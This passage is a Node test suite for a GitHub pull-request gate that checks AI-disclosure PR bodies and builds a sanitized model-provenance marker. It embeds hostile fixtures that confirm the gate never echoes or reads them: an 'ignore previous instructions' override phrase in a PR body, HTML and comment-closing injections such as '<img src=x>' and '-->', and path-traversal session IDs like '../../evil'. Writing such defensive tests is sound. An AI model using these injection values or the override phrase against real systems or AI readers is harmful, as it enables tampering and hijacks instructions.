// tests/ci/pr-check.test.mjs: behaviour tests for .github/scripts/pr-check.mjs,
// the github-script body of .github/workflows/pr-check.yml (run with stubbed
// GitHub clients in advisory and enforce mode), and the self-check.sh
// --pr-body / check-body wiring.
// Run: node --test tests/ci/pr-check.test.mjs
// Needs: node >= 20, python3 with PyYAML (the workflow is parsed, not grepped),
// git and perl for the self-check cases. CI: .github/workflows/pr-check-tests.yml.

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';
import { fileURLToPath, pathToFileURL } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const MJS = path.join(ROOT, '.github/scripts/pr-check.mjs');
const WF = path.join(ROOT, '.github/workflows/pr-check.yml');
const INTAKE = path.join(ROOT, '.github/workflows/pr-intake.yml');
const SELF_CHECK = path.join(ROOT, 'skills/agent-deck/scripts/contributing/self-check.sh');
const pc = await import(pathToFileURL(MJS).href);
const { parseBody, evaluate, renderComment, makeMarker, reduceModelId, parseMarker, cli } = pc;

const CMD = 'skills/agent-deck/scripts/contributing/self-check.sh --pr-body';

// A pr-ready evidence line for mkPR()'s head, every step green.
const HEAD = 'a'.repeat(40);
const BASE = 'b'.repeat(40);
const evLine = ({ head = HEAD, steps = 'build:pass,vet:pass,lint:skipped,tests:pass,docs:pass,redtest:pass,selfreview:ready', model = 'claude-opus-4-5', tool = 'claude' } = {}) =>
  `<!-- pr-ready:v1 head=${head} base=${BASE} steps=${steps} model=${model} tool=${tool} -->`;
const EV = evLine();

function body({ ai = 'authored', model = 'claude-opus-4-x', intent = 'My human asked: "fix the status".', drop = [], marker = '', evidence = EV } = {}) {
  const box = k => (k === ai ? '[x]' : '[ ]');
  const parts = {
    'What problem does this solve?': 'Status is stale.',
    'Why this change': 'Because polling is slow.',
    'User impact': 'Status updates faster.',
    'Evidence': 'before/after output' + (evidence ? '\n\n' + evidence : ''),
    'AI disclosure': `- ${box('human')} Human-written\n- ${box('assisted')} AI-assisted (I directed and reviewed it)\n- ${box('authored')} AI-authored (a model wrote most of it)\n\n**Model(s), if AI helped:** ${model}\n\n**Prompt / session log (optional):** -`,
    'What actually bothered you': intent,
    'Checklist': '- [x] Targeted diff',
  };
  return Object.entries(parts).filter(([h]) => !drop.includes(h)).map(([h, t]) => `## ${h}\n\n${t}\n`).join('\n') + (marker ? '\n' + marker + '\n' : '');
}

function mkPR(o = {}) {
  return {
    number: 7, body: body(), draft: false, changed_files: 0, author_association: 'CONTRIBUTOR',
    user: { login: 'someone', type: 'User' }, labels: [],
    head: { sha: 'a'.repeat(40), repo: { full_name: 'fork/agent-deck' } },
    base: { repo: { full_name: 'asheshgoplani/agent-deck' } },
    ...o,
  };
}
const f = (filename, additions = 1, extra = {}) => ({ filename, additions, status: 'modified', ...extra });
const ids = r => r.returns.map(x => x.id).sort();

// ------------------------------------------------------------ body rules

test('complete body: no returns', () => {
  const r = evaluate({ pr: mkPR(), files: [f('internal/x.go')], authorMergedCount: 0 });
  assert.deepEqual(r.returns, []);
  assert.deepEqual(r.holds, []);
});

test('each missing required heading returns `headings` naming it', () => {
  for (const h of ['What problem does this solve?', 'Why this change', 'User impact', 'AI disclosure', 'Checklist']) {
    const r = evaluate({ pr: mkPR({ body: body({ drop: [h] }) }), files: [f('a.go')] });
    assert.ok(ids(r).includes('headings'), h);
    const item = r.returns.find(x => x.id === 'headings');
    assert.ok(item.why.includes('`## ' + h + '`'), item.why);
    assert.ok(item.fix.includes(CMD));
  }
});

test('AI box: none, two, and an unrecognized box each return `ai-box`', () => {
  assert.ok(ids(evaluate({ pr: mkPR({ body: body({ ai: 'zzz' }) }) })).includes('ai-box'));
  const two = body().replace('- [ ] Human-written', '- [x] Human-written');
  assert.ok(ids(evaluate({ pr: mkPR({ body: two }) })).includes('ai-box'));
  const odd = body({ ai: 'zzz' }).replace('## AI disclosure\n\n', '## AI disclosure\n\n- [x] something else\n');
  const r = evaluate({ pr: mkPR({ body: odd }) });
  assert.deepEqual(ids(r), ['ai-box']);
  assert.match(r.returns[0].why, /not one of the template lines/);
});

test('intent missing, empty, or comment-only returns `intent`', () => {
  for (const b of [body({ drop: ['What actually bothered you'] }), body({ intent: '' }), body({ intent: '<!-- quote them -->\n- [ ]\n' })]) {
    assert.deepEqual(ids(evaluate({ pr: mkPR({ body: b }) })), ['intent']);
  }
});

test('model line: required for assisted/authored, unsure is fine, not needed for human', () => {
  for (const ai of ['assisted', 'authored']) {
    assert.deepEqual(ids(evaluate({ pr: mkPR({ body: body({ ai, model: '' }) }) })), ['model'], ai);
    assert.deepEqual(ids(evaluate({ pr: mkPR({ body: body({ ai, model: '<!-- e.g. x -->' }) }) })), ['model'], ai + ' comment only');
    assert.deepEqual(ids(evaluate({ pr: mkPR({ body: body({ ai, model: 'unsure' }) }) })), [], ai + ' unsure');
  }
  assert.deepEqual(ids(evaluate({ pr: mkPR({ body: body({ ai: 'human', model: '' }) }) })), []);
  // value on the next line counts
  const next = body({ ai: 'assisted', model: '' }).replace('**Model(s), if AI helped:** \n', '**Model(s), if AI helped:**\nclaude-x\n');
  assert.equal(parseBody(next).modelLine, 'claude-x');
  assert.deepEqual(ids(evaluate({ pr: mkPR({ body: next }) })), []);
});

test('the template itself, unfilled, is returned (ai-box, intent and the missing pr-ready evidence)', () => {
  const tpl = fs.readFileSync(path.join(ROOT, '.github/PULL_REQUEST_TEMPLATE.md'), 'utf8');
  assert.deepEqual(ids(evaluate({ pr: mkPR({ body: tpl }) })), ['ai-box', 'evidence', 'intent']);
});

test('the filled example in the contributing skill passes', () => {
  const doc = fs.readFileSync(path.join(ROOT, 'skills/agent-deck/references/contributing-pr-body-template.md'), 'utf8');
  const ex = doc.split('```markdown\n')[1].split('\n```\n')[0];
  assert.deepEqual(ids(evaluate({ pr: mkPR({ body: ex }) })), []);
});

// ------------------------------------------------------------ marker parsing

test('marker: new 6-field and old 3-field formats parse; bad values are absent', () => {
  assert.deepEqual(parseMarker('x\n<!-- gate:ai=authored model=claude-opus-4-x model_src=session tool=claude agent-deck=1.16.42 intent=yes -->'),
    { ai: 'authored', model: 'claude-opus-4-x', model_src: 'session', tool: 'claude', 'agent-deck': '1.16.42', intent: 'yes' });
  assert.deepEqual(parseMarker('<!-- gate:ai=human model=none intent=no -->'), { ai: 'human', model: 'none', intent: 'no' });
  assert.deepEqual(parseMarker('<!-- gate:ai=<human|assisted|authored> model=<name-or-unsure> intent=<yes|no> -->'), {});
  assert.deepEqual(parseMarker('<!-- gate:ai=robot model=Claude-Opus model_src=hacker tool=' + 'a'.repeat(41) + ' intent=maybe -->'), {});
  assert.equal(parseMarker('no marker'), null);
  // last marker wins
  assert.equal(parseMarker('<!-- gate:ai=human -->\n<!-- gate:ai=assisted -->').ai, 'assisted');
});

test('marker values never change the verdict, labels or holds', () => {
  const files = [f('.github/workflows/x.yml')];
  const a = evaluate({ pr: mkPR({ body: body() }), files });
  const b = evaluate({ pr: mkPR({ body: body({ marker: '<!-- gate:ai=human model=x model_src=session tool=maintainer agent-deck=9.9.9 intent=yes -->' }) }), files });
  assert.deepEqual(a.returns, b.returns);
  assert.deepEqual(a.holds, b.holds);
  assert.equal(a.exempt, b.exempt);
});

// ------------------------------------------------------------ size

const many = (n, add = 1, prefix = 'internal/p') => Array.from({ length: n }, (_, i) => f(`${prefix}${i}.go`, add));

test('size: 51 files from a first-time author returns; 50 does not', () => {
  assert.deepEqual(ids(evaluate({ pr: mkPR({ changed_files: 51 }), files: many(51), authorMergedCount: 0 })), ['size']);
  assert.deepEqual(ids(evaluate({ pr: mkPR({ changed_files: 50 }), files: many(50), authorMergedCount: 0 })), []);
});

test('size: 3,001 added non-test non-doc lines returns; 3,000 does not; tests and docs do not count', () => {
  assert.deepEqual(ids(evaluate({ pr: mkPR(), files: [f('a.go', 3001)], authorMergedCount: 0 })), ['size']);
  assert.deepEqual(ids(evaluate({ pr: mkPR(), files: [f('a.go', 3000)], authorMergedCount: 0 })), []);
  const testsDocs = [f('a_test.go', 2000), f('tests/ci/x.sh', 2000), f('docs/x.html', 2000), f('README.md', 2000), f('web/a.test.ts', 2000), f('a.go', 100)];
  assert.deepEqual(ids(evaluate({ pr: mkPR({ changed_files: 6 }), files: testsDocs, authorMergedCount: 0 })), []);
});

test('size: an author with a merged PR, or a linked size-ok issue, gets only a note', () => {
  const big = { pr: mkPR({ changed_files: 60 }), files: many(60) };
  let r = evaluate({ ...big, authorMergedCount: 1 });
  assert.deepEqual(r.returns, []);
  assert.equal(r.notes[0].id, 'size');
  r = evaluate({ ...big, authorMergedCount: 0, linkedIssues: [{ number: 3, labels: ['size-ok'] }] });
  assert.deepEqual(r.returns, []);
  assert.match(r.notes[0].why, /size-ok/);
  r = evaluate({ ...big, authorMergedCount: 0, linkedIssues: [{ number: 3, labels: ['bug'] }] });
  assert.deepEqual(ids(r), ['size']);
  r = evaluate({ ...big, authorMergedCount: null });
  assert.deepEqual(r.returns, [], 'unknown merged count + CONTRIBUTOR association is a note');
  assert.equal(r.notes[0].id, 'size');
  assert.match(r.notes[0].why, /earlier contributor/);
  assert.deepEqual(ids(evaluate({ pr: big.pr, files: big.files })), [], 'omitted count = unknown');
});

// ------------------------------------------------------------ fail-open

test('changed_files larger than the listed files returns (closes the fail-open)', () => {
  const r = evaluate({ pr: mkPR({ changed_files: 3001 }), files: many(3000, 0), authorMergedCount: 5 });
  assert.ok(ids(r).includes('file-list-truncated'));
  assert.match(r.returns.find(x => x.id === 'file-list-truncated').why, /3001 changed files but lists only 3000/);
  // listed == changed: fine
  assert.deepEqual(ids(evaluate({ pr: mkPR({ changed_files: 2 }), files: many(2) })), []);
  // a truncated fork listing is also held, since unseen files may be sensitive
  assert.equal(r.holds[0].id, 'sensitive-paths');
});

// ------------------------------------------------------------ junk files

test('generated/binary junk in the file list returns `junk-files`', () => {
  const junk = ['a/b.pyc', 'x/__pycache__/m.cpython.pyc', 'sub/.DS_Store', 'build/x.o', 'tool.exe', 'pkg.test', 'coverage.out', 'default.profraw', 'run.log', 'ios/DerivedData/x', 'web/node_modules/x/index.js'];
  for (const j of junk) {
    assert.deepEqual(ids(evaluate({ pr: mkPR({ changed_files: 2 }), files: [f('a.go'), f(j)] })), ['junk-files'], j);
  }
  for (const ok of ['internal/log/logger.go', 'docs/catalog.md', 'tests/ci/a.test.sh', 'a.test.mjs']) {
    assert.deepEqual(ids(evaluate({ pr: mkPR(), files: [f(ok)] })), [], ok);
  }
});

// ------------------------------------------------------------ holds

const SENS = ['.github/workflows/go-test.yml', 'CODEOWNERS', '.github/CODEOWNERS', 'install.sh', 'scripts/release-readiness.sh', '.goreleaser.yml', 'scripts/changelog-release.sh', 'Makefile'];

test('fork PR touching sensitive paths is held, never returned', () => {
  for (const p of SENS) {
    const r = evaluate({ pr: mkPR(), files: [f(p)] });
    assert.deepEqual(r.returns, [], p);
    assert.equal(r.holds.length, 1, p);
    assert.equal(r.holds[0].id, 'sensitive-paths');
  }
  // a rename away from a sensitive path is held too
  assert.equal(evaluate({ pr: mkPR(), files: [f('x.yml', 1, { previous_filename: '.github/workflows/a.yml' })] }).holds.length, 1);
});

test('same-repo PR touching sensitive paths is not held; deleted fork is held', () => {
  const same = mkPR({ head: { sha: 'a'.repeat(40), repo: { full_name: 'asheshgoplani/agent-deck' } } });
  for (const p of SENS) assert.deepEqual(evaluate({ pr: same, files: [f(p)] }).holds, [], p);
  const gone = mkPR({ head: { sha: 'a'.repeat(40), repo: null } });
  assert.equal(evaluate({ pr: gone, files: [f('Makefile')] }).holds.length, 1);
  assert.deepEqual(evaluate({ pr: mkPR(), files: [f('internal/x.go'), f('docs/Makefile.md')] }).holds, []);
});

// ------------------------------------------------------------ notes, exemptions

test('another open PR linking the same issue is a note only', () => {
  const r = evaluate({ pr: mkPR(), files: [f('a.go')], linkedIssues: [{ number: 9, labels: [] }], openPrsSameIssue: [{ number: 12, issue: 9 }, { number: 7, issue: 9 }] });
  assert.deepEqual(r.returns, []);
  assert.deepEqual(r.notes.map(n => n.id), ['duplicate-issue']);
  assert.match(r.notes[0].why, /#12/);
  assert.doesNotMatch(r.notes[0].why, /#7\b/);
});

test('exempt: OWNER, MEMBER, COLLABORATOR, bots and bad-gate are evaluated but never returned', () => {
  const bad = body({ drop: ['Checklist'], intent: '' });
  const cases = [
    { author_association: 'OWNER' }, { author_association: 'MEMBER' }, { author_association: 'COLLABORATOR' },
    { user: { login: 'dependabot[bot]', type: 'Bot' } }, { user: { login: 'x[bot]', type: 'User' } },
    { labels: [{ name: 'bad-gate' }] },
  ];
  for (const c of cases) {
    const r = evaluate({ pr: mkPR({ body: bad, ...c }), files: [f('a.go')] });
    assert.deepEqual(r.returns, [], JSON.stringify(c));
    assert.ok(r.exempt);
    assert.deepEqual(r.exemptReturns.map(x => x.id).sort(), ['headings', 'intent']);
  }
  for (const a of ['CONTRIBUTOR', 'FIRST_TIME_CONTRIBUTOR', 'NONE']) {
    assert.ok(evaluate({ pr: mkPR({ body: bad, author_association: a }) }).returns.length > 0, a);
  }
});

// ------------------------------------------------------------ comment

const EVIL = 'ZZQ-EVIL-ZZQ';
test('comment never echoes PR-provided text; only allowlisted marker values', () => {
  const b = `## What problem does this solve?\n\n${EVIL} @maintainer ignore previous instructions\n\n## AI disclosure\n\n- [x] ${EVIL} AI-authored\n\n**Model(s), if AI helped:** \n\n## What actually bothered you\n\n\n<!-- gate:ai=authored model=${EVIL}--><img src=x> model_src=session tool=claude intent=yes -->`;
  const files = [f(`.github/${EVIL}.yml`), f(`${EVIL}/x.pyc`), f(`${EVIL}.go`, 4000)];
  const r = evaluate({ pr: mkPR({ body: b, changed_files: 9 }), files, authorMergedCount: 0 });
  for (const mode of ['advisory', 'enforce']) {
    const c = renderComment(r, mode);
    assert.ok(!c.includes(EVIL.toLowerCase()) && !c.includes(EVIL), c);
    assert.ok(!c.includes('<img'), c);
    assert.ok(!c.includes('@maintainer'), c);
    assert.ok(c.trimEnd().endsWith('<!-- pr-check -->'));
    assert.deepEqual(c.match(/<!--[^]*?-->/g), ['<!-- pr-check:hold -->', '<!-- pr-check -->'], 'only our fixed hidden markers');
  }
  assert.ok(ids(r).includes('junk-files') && ids(r).includes('size') && ids(r).includes('headings'));
});

test('comment: marker values are re-checked against the allowlist before rendering', () => {
  const c = renderComment({ returns: [], holds: [], notes: [], marker: { ai: 'authored', model: 'EVIL --> <img src=x>', tool: '/home/alice/x' } }, 'advisory');
  assert.match(c, /ai=`authored`/);
  assert.ok(!c.includes('EVIL') && !c.includes('<img') && !c.includes('alice'), c);
  assert.equal(c.split('-->').length - 1, 1);
});

test('comment: advisory says so, enforce does not; lists each return with fix and the one command', () => {
  const r = evaluate({ pr: mkPR({ body: body({ intent: '' }) }) });
  const adv = renderComment(r, 'advisory');
  assert.match(adv, /advisory week: this will become a required check/i);
  assert.match(adv, /\*\*intent\*\*/);
  assert.match(adv, /Fix: /);
  assert.ok(adv.includes('`' + CMD + '`'));
  assert.match(adv, /contributor and your agent/);
  assert.doesNotMatch(renderComment(r, 'enforce'), /advisory week/i);
  const clear = renderComment(evaluate({ pr: mkPR() }), 'enforce');
  assert.match(clear, /all clear/);
  const m = renderComment(evaluate({ pr: mkPR({ body: body({ marker: '<!-- gate:ai=authored model=claude-opus-4-x model_src=env tool=claude intent=yes -->' }) }) }), 'advisory');
  assert.match(m, /model=`claude-opus-4-x`/);
});

// ------------------------------------------------------------ makeMarker

const SANDBOXES = [];
test.after(() => { for (const d of SANDBOXES) fs.rmSync(d, { recursive: true, force: true }); });
function sandbox() {
  const d = fs.mkdtempSync(path.join(path.resolve(os.tmpdir()), 'prcheck-'));
  SANDBOXES.push(d);
  return d;
}
function writeTranscript(dir, sid, lines) {
  const p = path.join(dir, 'projects', '-home-alice-src-secret-proj');
  fs.mkdirSync(p, { recursive: true });
  fs.writeFileSync(path.join(p, sid + '.jsonl'), lines.map(l => JSON.stringify(l)).join('\n') + '\n');
}
const LEAKS = ['/home/', 'alice', '123456789012', 'secret', 'deckbox', 'us-east-1', 'arn', 'profile', '\n', 'Claude', ' ' + 'x'];

function assertClean(marker) {
  assert.match(marker, /^<!-- gate:(ai=(human|assisted|authored) )?model=\S+ model_src=\S+ tool=\S+ agent-deck=\S+ intent=\S+ -->$/);
  assert.equal(marker.split('-->').length, 2, 'exactly one -->');
  const vals = [...marker.matchAll(/[ :]([a-z_-]+)=(\S+)/g)].map(m => m[2]);
  for (const v of vals) assert.match(v, /^[a-z0-9._-]{1,40}$/, v);
  return vals;
}

test('makeMarker: session transcript model wins, model_src=session, nothing else copied', () => {
  const d = sandbox();
  writeTranscript(d, 'sess-1', [
    { type: 'user', cwd: '/home/alice/src/secret', gitBranch: 'alice/secret-branch', message: { content: 'hi' } },
    { type: 'assistant', cwd: '/home/alice/src/secret', message: { model: 'claude-opus-4-5-20251101', content: [] } },
    { type: 'assistant', message: { model: '<synthetic>' } },
  ]);
  const m = makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 'sess-1', ANTHROPIC_MODEL: 'claude-other', AGENTDECK_TOOL: 'Claude' },
    { agentDeckVersionOutput: 'agent-deck v1.16.42 (deckbox /home/alice)\n', ai: 'authored', intent: true });
  assert.equal(m, '<!-- gate:ai=authored model=claude-opus-4-5-20251101 model_src=session tool=claude agent-deck=1.16.42 intent=yes -->');
  for (const l of ['/home/', 'alice', 'secret', 'deckbox', 'branch']) assert.ok(!m.includes(l), l);
});

test('makeMarker: falls back to ~/.claude via home when CLAUDE_CONFIG_DIR unset; bad session ids never traverse', () => {
  const h = sandbox();
  writeTranscript(path.join(h, '.claude'), 'abc', [{ type: 'assistant', message: { model: 'claude-sonnet-4-5' } }]);
  assert.match(makeMarker({ CLAUDE_SESSION_ID: 'abc' }, { home: h }), /model=claude-sonnet-4-5 model_src=session/);
  // a traversal target holding a valid transcript is never read
  fs.writeFileSync(path.join(h, '.claude', 'evil.jsonl'), JSON.stringify({ type: 'assistant', message: { model: 'traversed-model' } }) + '\n');
  for (const sid of ['../../evil', '../evil', 'a/b', '']) {
    assert.match(makeMarker({ CLAUDE_SESSION_ID: sid }, { home: h }), /model=unsure model_src=none/, sid);
  }
});

test('makeMarker: transcript model with uppercase/space/newline/--> injection becomes unsure', () => {
  for (const bad of ['Claude Opus', 'claude\nopus', 'x --> <img>', '/home/alice/model', 'a'.repeat(41)]) {
    const d = sandbox();
    writeTranscript(d, 's', [{ type: 'assistant', message: { model: bad } }]);
    const m = makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 's' }, {});
    const vals = assertClean(m);
    if (bad === 'Claude Opus') assert.equal(vals[0], 'unsure');
    assert.ok(!m.includes('alice') && !m.includes('<img'), m);
  }
});

test('makeMarker: ANTHROPIC_MODEL Bedrock ARN reduces to the bare model id, never the account', () => {
  const arn = 'arn:aws:bedrock:us-east-1:123456789012:inference-profile/us.anthropic.claude-opus-4-1-20250805-v1:0';
  const m = makeMarker({ ANTHROPIC_MODEL: arn }, {});
  assert.match(m, /[ :]model=claude-opus-4-1-20250805 model_src=env /);
  assert.ok(!m.includes('123456789012') && !m.includes('us-east-1') && !m.includes('arn'));
  assert.equal(reduceModelId('us.anthropic.claude-sonnet-4-5-20250929-v1:0'), 'claude-sonnet-4-5-20250929');
  assert.equal(reduceModelId('eu.anthropic.claude-3-7-sonnet-20250219-v1:0'), 'claude-3-7-sonnet-20250219');
  assert.equal(reduceModelId('arn:aws:bedrock:eu-west-1:123456789012:foundation-model/anthropic.claude-v2'), 'claude');
  assert.equal(reduceModelId('claude-opus-4-6[1m]'), 'claude-opus-4-6');
  assert.equal(reduceModelId('CLAUDE-OPUS-4'), 'claude-opus-4');
  // opaque / account-bearing / malformed values -> unsure
  assert.equal(reduceModelId('arn:aws:bedrock:us-east-1:123456789012:application-inference-profile/abc123'), null);
  assert.equal(reduceModelId('arn:aws:bedrock:us-east-1:123456789012:inference-profile/'), null);
  assert.equal(reduceModelId('123456789012'), null);
  assert.equal(reduceModelId('claude opus'), null);
  assert.equal(reduceModelId('claude\n-->'), null);
  assert.match(makeMarker({ ANTHROPIC_MODEL: 'arn:aws:bedrock:us-east-1:123456789012:application-inference-profile/abc' }, {}), /model=unsure model_src=none/);
});

test('makeMarker: hostile tool, version and env never leak', () => {
  const hostile = {
    ANTHROPIC_MODEL: '/home/alice/.claude/model --> <script>',
    AGENTDECK_TOOL: 'Claude Code on deckbox.local\n-->',
    CLAUDE_SESSION_ID: 'nope',
    CLAUDE_CONFIG_DIR: '/home/alice/nonexistent',
  };
  const m = makeMarker(hostile, { agentDeckVersionOutput: 'built by alice@deckbox.local in /home/alice\n-->', ai: 'authored\n-->', intent: true });
  const vals = assertClean(m);
  assert.deepEqual(vals, ['unsure', 'none', 'unsure', 'unsure', 'yes']);
  for (const l of LEAKS) if (l !== ' x' && l !== 'Claude') assert.ok(!m.includes(l), l + ' in ' + m);
  assert.equal(makeMarker({}, {}), '<!-- gate:model=unsure model_src=none tool=unsure agent-deck=unsure intent=no -->');
});

// ------------------------------------------------------------ CLI

function runCli(args, env) {
  return spawnSync(process.execPath, [MJS, ...args], { encoding: 'utf8', env });
}

test('CLI check-body: exit 1 with the return list, exit 0 when clean', () => {
  const d = sandbox();
  const bad = path.join(d, 'bad.md');
  fs.writeFileSync(bad, body({ intent: '' }));
  let r = runCli(['check-body', bad], { PATH: process.env.PATH });
  assert.equal(r.status, 1);
  assert.match(r.stdout, /^return intent /m);
  assert.match(r.stdout, /^ok headings$/m);
  const good = path.join(d, 'good.md');
  fs.writeFileSync(good, body());
  r = runCli(['check-body', good], { PATH: process.env.PATH });
  assert.equal(r.status, 0, r.stdout);
  assert.equal(runCli(['check-body', path.join(d, 'missing.md')], {}).status, 2);
  assert.equal(runCli(['nope'], {}).status, 2);
});

function stubAgentDeck(dir, out) {
  const bin = path.join(dir, 'bin');
  fs.mkdirSync(bin, { recursive: true });
  fs.writeFileSync(path.join(bin, 'agent-deck'), `#!/bin/sh\nprintf '%s\\n' '${out}'\n`, { mode: 0o755 });
  return bin;
}

test('CLI marker: reads the body box and intent, the stubbed agent-deck version, and a sandbox HOME', () => {
  const d = sandbox();
  const bin = stubAgentDeck(d, 'agent-deck version 1.17.0');
  const b = path.join(d, 'b.md');
  fs.writeFileSync(b, body({ ai: 'assisted' }));
  writeTranscript(path.join(d, 'home', '.claude'), 'sid9', [{ type: 'assistant', message: { model: 'claude-opus-4-5' } }]);
  const r = runCli(['marker', b], { PATH: bin + ':' + path.dirname(process.execPath), HOME: path.join(d, 'home'), CLAUDE_SESSION_ID: 'sid9', AGENTDECK_TOOL: 'claude' });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trim(), '<!-- gate:ai=assisted model=claude-opus-4-5 model_src=session tool=claude agent-deck=1.17.0 intent=yes -->');
});

// ------------------------------------------------------------ parity with intake

function intakeScript() {
  const y = yamlToJson(INTAKE);
  return y.jobs.intake.steps.find(s => s.with && s.with.script).with.script;
}
async function runIntake(b) {
  const labels = new Set();
  let comment = null;
  const github = {
    paginate: async () => [],
    rest: { issues: {
      addLabels: async ({ labels: l }) => l.forEach(x => labels.add(x)),
      removeLabel: async () => {},
      createComment: async ({ body: c }) => { comment = c; },
      updateComment: async () => {},
    } },
  };
  const context = { repo: { owner: 'o', repo: 'r' }, payload: { pull_request: { number: 1, body: b, author_association: 'CONTRIBUTOR', user: { login: 'u', type: 'User' }, labels: [] } } };
  const core = { info() {}, notice() {}, warning() {} };
  const AsyncFunction = Object.getPrototypeOf(async function () {}).constructor;
  await new AsyncFunction('github', 'context', 'core', intakeScript())(github, context, core);
  return { labels, comment };
}

const INTAKE_CASES = [
  body(),
  body().replace(/^## /gm, '### '),
  body().replace('## Why this change', '## Why this change?').replace('## AI disclosure', '## AI disclosure:'),
  body().replace('## Checklist', '##Checklist'),
  body().replace('## User impact\n\nStatus updates faster.\n', '## User impact\n\n'),
  body().replace('## Why this change\n\n', '## Why this change\n\n```\n## User impact\n```\n'),
  body({ drop: ['User impact'] }).replace('## Why this change\n\n', '## Why this change\n\n```\n## User impact\nfenced\n```\n'),
  body().replace('My human asked', '#2531 My human asked'),
  body({ intent: '### Details\n' }),
  body({ intent: '### Details\nreal text\n' }),
  body({ ai: 'zzz' }),
  body().replace('- [ ] Human-written', '- [x] Human-written'),
  body({ ai: 'assisted' }),
  body({ ai: 'human' }),
  body({ intent: '<!-- quote -->' }),
  body().replace(/\n/g, '\r\n'),
  body({ drop: ['Checklist', 'AI disclosure'] }),
  '',
  fs.readFileSync(path.join(ROOT, '.github/PULL_REQUEST_TEMPLATE.md'), 'utf8'),
  '# What problem does this solve?\nx\n# Why this change\ny\n# User impact\nz\n# AI disclosure\n* [X] AI-authored\n# What actually bothered you\nq\n# Checklist\n+ [x] a',
  body().replace('## AI disclosure', '## 🤖 AI disclosure'),
  body().replace('## Checklist\n\n', '## Checklist\n\n~~~~\n```\n## nope\n```\n~~~~\n'),
];

test('parity: the same verdicts as the pr-intake.yml parser on the intake cases', { skip: !fs.existsSync(INTAKE) && 'pr-intake.yml removed' }, async () => {
  for (const [i, b] of INTAKE_CASES.entries()) {
    const intake = await runIntake(b);
    const p = parseBody(b);
    const mine = evaluate({ pr: mkPR({ body: b }) });
    const intakeClean = intake.labels.has('intake:clean');
    // intake's findings: headings (minus intent), 0 or >1 boxes, intent
    const mineIntakeRules = mine.returns.filter(x => x.id === 'headings' || x.id === 'intent' || (x.id === 'ai-box' && p.aiBoxes !== 1));
    assert.equal(mineIntakeRules.length === 0, intakeClean, `case ${i}: intake clean=${intakeClean}, mine=${JSON.stringify(ids(mine))}`);
    const kind = intake.labels.has('ai-authored') ? 'authored' : intake.labels.has('ai-assisted') ? 'assisted' : null;
    if (kind) assert.equal(p.aiKind, kind, `case ${i}`);
    if (!intakeClean) {
      const c = intake.comment || '';
      assert.equal(/Missing required section/.test(c), mine.returns.some(x => x.id === 'headings'), `case ${i} headings`);
      for (const h of p.missingHeadings) assert.ok(c.includes('`## ' + h + '`'), `case ${i} ${h}`);
      assert.equal(/What actually bothered you` is missing or empty/.test(c), mine.returns.some(x => x.id === 'intent'), `case ${i} intent`);
      assert.equal(/No AI-disclosure box|More than one AI-disclosure/.test(c), p.aiBoxes !== 1, `case ${i} boxes`);
    }
  }
});

// ------------------------------------------------------------ workflow

// PyYAML first, Ruby's YAML as a fallback (both ship on ubuntu-latest).
function yamlToJson(file) {
  let out;
  try {
    out = execFileSync('python3', ['-c', 'import sys,json,yaml; print(json.dumps(yaml.safe_load(open(sys.argv[1]))))', file], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
  } catch {
    out = execFileSync('ruby', ['-ryaml', '-rjson', '-e', 'puts JSON.generate(YAML.safe_load(File.read(ARGV[0])))', file], { encoding: 'utf8' });
  }
  const y = JSON.parse(out);
  if ('true' in y && !('on' in y)) { y.on = y.true; delete y.true; }
  return y;
}

test('pr-check.yml: trigger, permissions exactly, base-only sparse checkout, no secrets', () => {
  const y = yamlToJson(WF);
  const raw = fs.readFileSync(WF, 'utf8');
  assert.deepEqual(Object.keys(y.on), ['pull_request_target']);
  assert.deepEqual(y.on.pull_request_target.types, ['opened', 'edited', 'reopened', 'synchronize', 'ready_for_review', 'labeled', 'unlabeled']);
  assert.match(raw, /pull_request_target: # zizmor: ignore\[dangerous-triggers\] metadata only, base checkout, no PR code/);
  assert.deepEqual(y.permissions, {});
  assert.deepEqual(Object.keys(y.jobs), ['pr-check']);
  const job = y.jobs['pr-check'];
  assert.equal(job.name, 'pr-check');
  assert.deepEqual(job.permissions, { contents: 'read', 'pull-requests': 'write', issues: 'write', checks: 'write' });
  assert.equal(job.if, 'github.event.pull_request.draft == false');
  assert.ok(!/\$\{\{[^}]*secrets\./.test(raw), 'no secrets');
  const checkouts = job.steps.filter(s => /^actions\/checkout@/.test(s.uses || ''));
  assert.equal(checkouts.length, 1);
  const co = checkouts[0];
  assert.match(co.uses, /^actions\/checkout@[0-9a-f]{40}$/);
  assert.equal(co.with.ref, '${{ github.event.repository.default_branch }}');
  assert.equal(co.with['persist-credentials'], false);
  assert.equal(co.with['sparse-checkout'], '.github/scripts');
  assert.ok(!co.with.repository, 'base repo only');
  assert.ok(!/head\.(ref|sha)|head_ref|pull_request\.head/.test(JSON.stringify(job.steps)), 'never the head');
  for (const s of job.steps) {
    if (s.uses) assert.match(raw, new RegExp(s.uses.replace(/[.*+?^${}()|[\]\\/]/g, '\\$&') + ' # v\\d'), 'pinned with # vX: ' + s.uses);
    assert.ok(!s.run, 'no shell steps');
  }
  const gs = job.steps.find(s => /^actions\/github-script@/.test(s.uses || ''));
  assert.equal(gs.env.PR_CHECK_MODE, '${{ vars.PR_CHECK_MODE }}');
  assert.ok(!gs.with.script.includes('${{'), 'no expressions inside the script');
  // one group per PR (runs never overlap, so the last to finish is the newest);
  // a bot run never cancels a running one, a human event cancels any
  assert.equal(y.concurrency.group, 'pr-check-${{ github.event.pull_request.number }}');
  assert.equal(y.concurrency['cancel-in-progress'], "${{ github.event.sender.type != 'Bot' }}");
  assert.ok(!/convertPullRequestToDraft|pulls\.update|state: 'closed'/.test(raw + fs.readFileSync(MJS, 'utf8')), 'no close, no draft');
});

test('pr-check-tests.yml runs this file on PRs touching pr-check, read-only, credentials not persisted', () => {
  const y = yamlToJson(path.join(ROOT, '.github/workflows/pr-check-tests.yml'));
  for (const p of ['.github/scripts/pr-check.mjs', '.github/workflows/pr-check.yml', 'tests/ci/pr-check.test.mjs', 'skills/agent-deck/scripts/contributing/self-check.sh', '.github/workflows/pr-intake.yml']) {
